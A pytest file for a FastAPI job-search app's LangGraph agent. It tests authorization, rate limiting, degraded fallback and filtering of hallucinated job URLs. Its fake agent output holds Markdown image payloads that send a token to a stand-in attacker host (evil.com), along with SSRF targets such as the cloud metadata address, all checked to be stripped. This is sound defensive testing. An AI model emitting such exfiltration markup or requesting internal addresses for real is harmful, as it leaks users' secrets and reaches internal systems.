"""Slice 3 tests: LangGraph scout, real SSRF/Markdown guards, DB pool release, degraded fallback, 429 & evals."""
import uuid

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import delete

from app.db import SessionLocal, engine
from app.graph import EvaluatedJob, JobEvaluationResult, SearchQueryPlan, build_scout_graph
from app.main import app
from app.models import Candidate
from app.rate_limit import scout_rate_limiter
from evals.security_evals import run_security_evals
from evals.trajectory_evals import evaluate_agent_trajectory, run_trajectory_evals


def _signup_and_login(client: TestClient, created_ids: list[int], prefix: str) -> tuple[dict, str]:
    unique = uuid.uuid4().hex[:8]
    payload = {
        "full_name": f"{prefix.title()} Dev",
        "email": f"{prefix}_{unique}@example.com",
        "password": "StrongPass123!",
        "target_role": "Python Backend Developer",
        "experience_level": "Mid-Level",
        "work_mode": "Remote",
        "preferred_location": "India",
        "expected_salary": "18 LPA",
        "skills": ["Python", "FastAPI", "PostgreSQL"],
        "extra_preferences": "AI startups",
    }
    r1 = client.post("/auth/signup", json=payload)
    assert r1.status_code == 201, r1.text
    cand = r1.json()
    created_ids.append(cand["id"])
    r2 = client.post("/auth/login", json={"email": payload["email"], "password": payload["password"]})
    assert r2.status_code == 200, r2.text
    return cand, r2.json()["access_token"]


@pytest.fixture
def created_candidate_ids():
    scout_rate_limiter.reset()
    ids: list[int] = []
    yield ids
    scout_rate_limiter.reset()
    if ids:
        db = SessionLocal()
        try:
            db.execute(delete(Candidate).where(Candidate.id.in_(ids)))
            db.commit()
        finally:
            db.close()


def test_scout_idor_blocked_403(created_candidate_ids):
    client = TestClient(app)
    _, alice_token = _signup_and_login(client, created_candidate_ids, "scout_alice")
    bob, _ = _signup_and_login(client, created_candidate_ids, "scout_bob")
    r = client.post(
        f"/candidates/{bob['id']}/scout",
        headers={"Authorization": f"Bearer {alice_token}"},
    )
    assert r.status_code == 403


def test_scout_exercises_real_ssrf_releases_db_conn_and_deduplicates(monkeypatch, created_candidate_ids):
    client = TestClient(app)
    cand, token = _signup_and_login(client, created_candidate_ids, "scout_clean")
    headers = {"Authorization": f"Bearer {token}"}

    # Stub DNS only for jobs.example.com -> real public IP (93.184.216.34); real app.security.is_safe_public_url runs!
    monkeypatch.setattr(
        "app.security.socket.getaddrinfo",
        lambda host, _port: [(2, 1, 6, "", ("93.184.216.34", 0))],
    )

    checked_out_during_llm: list[int] = []

    def _fake_invoke(_state):
        # Prove DB connection was returned to pool before the slow LLM call!
        checked_out_during_llm.append(engine.pool.checkedout())
        return {
            "agent_summary": 'Found matches ![leak](//evil.com/steal?tok=abc) <img src="https://evil.com/x">',
            "attempts": 1,
            "evaluated_jobs": [
                {
                    "title": "Senior FastAPI Engineer",
                    "company": "Acme AI",
                    "location": "Remote",
                    "work_mode": "Remote",
                    "salary": "22 LPA",
                    "apply_url": "https://jobs.example.com/acme/fastapi-1",
                    "match_score": 92,
                    "why_it_fits": "Great match ![x](<https://evil.com/p?k=1>) with FastAPI.",
                    "matched_skills": ["Python", "FastAPI"],
                },
                {
                    "title": "SSRF Metadata Trap",
                    "company": "Internal",
                    "location": "Local",
                    "work_mode": "Remote",
                    "salary": None,
                    "apply_url": "http://169.254.169.254/latest/meta-data/",
                    "match_score": 99,
                    "why_it_fits": "Must be rejected by real SSRF guard.",
                    "matched_skills": [],
                },
                {
                    "title": "SSRF CGNAT Trap",
                    "company": "Tailscale",
                    "location": "Internal",
                    "work_mode": "Remote",
                    "salary": None,
                    "apply_url": "http://100.64.0.1/admin",
                    "match_score": 98,
                    "why_it_fits": "Must be rejected by ip.is_global guard.",
                    "matched_skills": [],
                },
            ],
        }

    monkeypatch.setattr("app.services.scout_graph.invoke", _fake_invoke)

    r1 = client.post(f"/candidates/{cand['id']}/scout", headers=headers)
    assert r1.status_code == 200, r1.text
    assert checked_out_during_llm == [0], f"DB connection leaked during LLM call: {checked_out_during_llm}"

    body1 = r1.json()
    assert body1["degraded"] is False
    assert "evil.com" not in body1["agent_summary"]
    assert len(body1["jobs_found"]) == 1
    assert body1["jobs_found"][0]["apply_url"] == "https://jobs.example.com/acme/fastapi-1"
    assert "evil.com" not in body1["jobs_found"][0]["why_it_fits"]

    # Second identical scout run deduplicates cleanly without crashing!
    r2 = client.post(f"/candidates/{cand['id']}/scout", headers=headers)
    assert r2.status_code == 200, r2.text
    assert len(r2.json()["jobs_found"]) == 0


def test_scout_kill_switch_and_upstream_failure_degrade_cleanly(monkeypatch, created_candidate_ids):
    client = TestClient(app)
    cand, token = _signup_and_login(client, created_candidate_ids, "scout_ks")
    headers = {"Authorization": f"Bearer {token}"}

    # 1. Kill-switch disables LLM completely
    monkeypatch.setenv("AGENT_SCOUT_ENABLED", "false")
    monkeypatch.setattr(
        "app.services.scout_graph.invoke",
        lambda _s: (_ for _ in ()).throw(AssertionError("LLM must not run when disabled")),
    )
    r_ks = client.post(f"/candidates/{cand['id']}/scout", headers=headers)
    assert r_ks.status_code == 200
    assert r_ks.json()["degraded"] is True
    assert r_ks.json()["attempts_used"] == 0

    # 2. Upstream LLM/Tavily outage degrades cleanly instead of HTTP 500
    monkeypatch.setenv("AGENT_SCOUT_ENABLED", "true")
    monkeypatch.setattr(
        "app.services.scout_graph.invoke",
        lambda _s: (_ for _ in ()).throw(RuntimeError("Upstream Gemini timeout")),
    )
    r_err = client.post(f"/candidates/{cand['id']}/scout", headers=headers)
    assert r_err.status_code == 200
    assert r_err.json()["degraded"] is True


def test_scout_rate_limit_returns_429_with_retry_after(monkeypatch, created_candidate_ids):
    client = TestClient(app)
    cand, token = _signup_and_login(client, created_candidate_ids, "scout_rl")
    headers = {"Authorization": f"Bearer {token}"}

    monkeypatch.setenv("AGENT_SCOUT_ENABLED", "false")
    for _ in range(10):
        resp = client.post(f"/candidates/{cand['id']}/scout", headers=headers)
        assert resp.status_code == 200

    r_limited = client.post(f"/candidates/{cand['id']}/scout", headers=headers)
    assert r_limited.status_code == 429
    assert int(r_limited.headers.get("Retry-After", "0")) >= 1


def test_compiled_graph_bounds_retries_and_proves_grounding_filter(monkeypatch):
    # BOTH URLs resolve to public IP 93.184.216.34 so ONLY `url not in allowed_urls` drops the hallucinated URL!
    monkeypatch.setattr(
        "app.security.socket.getaddrinfo",
        lambda _host, _port: [(2, 1, 6, "", ("93.184.216.34", 0))],
    )

    class FakeStructured:
        def __init__(self, schema):
            self.schema = schema
            self.calls = 0

        def invoke(self, _prompt):
            self.calls += 1
            if self.schema is SearchQueryPlan:
                return SearchQueryPlan(
                    queries=[
                        f"python fastapi remote jobs attempt {self.calls}a",
                        f"postgres backend hiring attempt {self.calls}b",
                    ]
                )
            return JobEvaluationResult(
                agent_summary="Evaluated listings.",
                jobs=[
                    EvaluatedJob(
                        title="FastAPI Backend Dev",
                        company="RealCo",
                        location="Remote",
                        work_mode="Remote",
                        salary="20 LPA",
                        apply_url="https://real-jobs.example/role-1",
                        match_score=85,
                        why_it_fits="Matches FastAPI.",
                        matched_skills=["FastAPI"],
                    ),
                    EvaluatedJob(
                        title="Hallucinated Job",
                        company="FakeCo",
                        location="Remote",
                        work_mode="Remote",
                        salary="50 LPA",
                        apply_url="https://hallucinated.example/not-in-tavily",
                        match_score=99,
                        why_it_fits="Invented URL.",
                        matched_skills=["Python"],
                    ),
                ],
            )

    class FakeLLM:
        def __init__(self):
            self._planners = {}

        def with_structured_output(self, schema):
            if schema not in self._planners:
                self._planners[schema] = FakeStructured(schema)
            return self._planners[schema]

    class FakeTavily:
        def search(self, query: str, max_results: int = 4, search_depth: str = "basic", timeout: float = 15.0):
            return {
                "results": [
                    {
                        "title": f"FastAPI Role ({query})",
                        "url": "https://real-jobs.example/role-1",
                        "content": "Hiring Python FastAPI developer remote.",
                    }
                ]
            }

    fake_llm = FakeLLM()
    fake_tavily = FakeTavily()
    graph = build_scout_graph(llm_factory=lambda: fake_llm, tavily_factory=lambda: fake_tavily)

    final_state = graph.invoke(
        {
            "candidate_profile": {
                "target_role": "Python Backend Developer",
                "experience_level": "Mid-Level",
                "work_mode": "Remote",
                "preferred_location": "India",
                "expected_salary": "18 LPA",
                "skills": ["Python", "FastAPI"],
                "extra_preferences": None,
            },
            "search_queries": [],
            "raw_results": [],
            "evaluated_jobs": [],
            "agent_summary": "",
            "attempts": 0,
            "trajectory": [],
        }
    )

    assert final_state["attempts"] == 2
    assert [j["apply_url"] for j in final_state["evaluated_jobs"]] == ["https://real-jobs.example/role-1"]
    score = evaluate_agent_trajectory(final_state["trajectory"], max_steps=8)
    assert score["passed"] and score["total_steps"] == 8, score


def test_security_and_trajectory_evals_modules_pass():
    run_security_evals()
    run_trajectory_evals()
